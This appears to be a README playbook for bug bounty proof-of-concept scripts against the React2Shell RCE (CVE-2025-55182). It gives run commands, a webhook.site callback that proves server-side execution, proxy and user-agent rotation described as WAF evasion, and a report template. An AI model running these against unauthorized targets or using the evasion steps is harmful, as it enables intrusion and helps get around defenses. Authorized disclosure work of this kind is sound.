# React2Shell PoC Testing Playbook v2.17

**Version:** v2.17 | **Updated:** December 6, 2025

Safe proof-of-concept commands for demonstrating CVE-2025-55182 (React Server Components RCE) to bug bounty programs.

---

## Quick Start

**Prerequisites:**
1. Set proxy: `export PROXY="http://username:password@p.webshare.io:80"`
2. (Optional) Get callback URL from https://webhook.site

**Commands:**
```bash
# Step 1: Validate vulnerability (SAFE - no exploitation)
python3 safe_poc_validator.py -u https://target.com -o validation_evidence.json

# Step 2: Prove code execution (SAFE - harmless math calculation)
python3 math_poc.py -u https://target.com -o math_evidence.json

# Step 3 (Optional): With callback verification (MOST CONVINCING)
python3 math_poc.py -u https://target.com --callback https://webhook.site/YOUR-ID -o math_evidence.json
```

**What the scripts do automatically:**
- Use `$PROXY` for IP rotation
- Rotate user-agents to avoid WAF detection
- Add bug bounty headers (`X-Bug-Bounty-Handle: apskis`)
- Collect timestamps and metadata for evidence

---

## Scripts Overview

### `safe_poc_validator.py` - Safe Validation
Confirms vulnerability exists without code execution.

**What it checks:**
- WAF protection (Cloudflare, AWS WAF, Google Cloud Armor, Akamai)
- RSC endpoints (`/_next/rsc`, `/api/__nextjs_action`)
- Flight protocol indicators (`$$`, `Symbol(`, `react.element`)

**Example output:**
```
[CRITICAL] VULNERABLE - Status: 200
Flight protocol markers detected:
  • Flight protocol delimiter
  • React element marker
```

### `math_poc.py` - Code Execution Proof
Demonstrates actual code execution using harmless mathematical calculation.

**What it does:**
- Generates random numbers (e.g., 5 + 3)
- Sends payload to execute calculation on server
- Checks response for calculation result
- Optionally sends result to callback URL (definitive proof)

**Why it's safe:**
- Only performs arithmetic (no system commands)
- No data exfiltration or file system access

---

## Important Notes

**ONLY test if:**
- Target is in-scope for bug bounty program
- Scanner confirmed vulnerability indicators
- Program rules allow PoC development
- You're following responsible disclosure

**NEVER:**
- Execute arbitrary commands on production
- Exfiltrate real data
- Cause service disruption
- Test on out-of-scope targets

**Callback is DEFINITIVE proof:**
- If NO callback received = NO code execution
- Callback is the only reliable proof of RCE
- Wait 30-60 seconds, then check webhook.site

---

## Command Options

Both scripts support:
- `-u, --url URL` - Target URL (required)
- `--proxy PROXY` - Proxy URL (or set PROXY env var)
- `--callback CALLBACK` - Callback URL (webhook.site)
- `-o, --output OUTPUT` - Save results to JSON
- `--timeout TIMEOUT` - Request timeout (default: 15s)
- `--ca-cert CA_CERT` - CA certificate for internal sites

**math_poc.py also supports:**
- `-e, --endpoint ENDPOINT` - RSC endpoint (default: /_next/rsc)

---

## Troubleshooting

**Connection issues:**
```bash
# Increase timeout for slow targets
python3 safe_poc_validator.py -u https://target.com --timeout 30

# For internal/corporate sites
python3 safe_poc_validator.py -u https://internal.corp.com --ca-cert /path/to/ca-bundle.crt
```

**SSL errors:**
- `WRONG_VERSION_NUMBER`: Target may require VPN/internal access
- `CERTIFICATE_VERIFY_FAILED`: Try `--ca-cert` option
- `TLS_ALERT_INTERNAL_ERROR`: Target may require client certificate

**WAF blocking:**
Scripts automatically rotate user-agents and rate-limit requests. If still blocked:
1. Use a different proxy IP
2. Wait 5-10 minutes before retrying
3. Check if target has IP-based rate limiting

---

## Evidence Collection

Before submitting bug bounty report:
- `validation_evidence.json` - Endpoint validation results
- `math_evidence.json` - Code execution proof (if applicable)
- Screenshot of webhook.site callback (if used)
- Screenshot of vulnerable endpoint response

---

## Bug Bounty Report Template

**Title:**
```
Remote Code Execution (RCE) via CVE-2025-55182 in React Server Components
```

**Summary:**
```
The target application uses React Server Components vulnerable to CVE-2025-55182,
allowing unauthenticated remote code execution. CVSS: 10.0 (Critical).

Evidence attached:
- validation_evidence.json
- math_evidence.json
- callback_screenshot.png (if applicable)
```

**Severity:**
- **CVSS:** 10.0 (Critical)
- **Priority:** P0 (Active exploitation by Chinese APT groups since Dec 3, 2025)

**Steps to Reproduce:**
```bash
python3 safe_poc_validator.py -u https://target.com -o validation_evidence.json
python3 math_poc.py -u https://target.com --callback https://webhook.site/ID -o math_evidence.json
```

**Recommended Fix:**
```bash
# Upgrade React
npm install react@19.0.1 react-dom@19.0.1

# Upgrade Next.js (if applicable)
npm install next@15.0.5
```

---

## References

- [React Security Advisory](https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components)
- [CVE-2025-55182](https://nvd.nist.gov/vuln/detail/CVE-2025-55182)
- [AWS Threat Intelligence Report](https://aws.amazon.com/blogs/security/china-nexus-cyber-threat-groups-rapidly-exploit-react2shell-vulnerability-cve-2025-55182/)
- [SecurityWeek: Active Exploitation](https://www.securityweek.com/chinese-hackers-exploiting-react2shell-vulnerability/)

---

**Remember:** The goal is to prove the vulnerability exists safely. Math calculations and callback verification are sufficient evidence for any bug bounty program. Never cause actual harm.
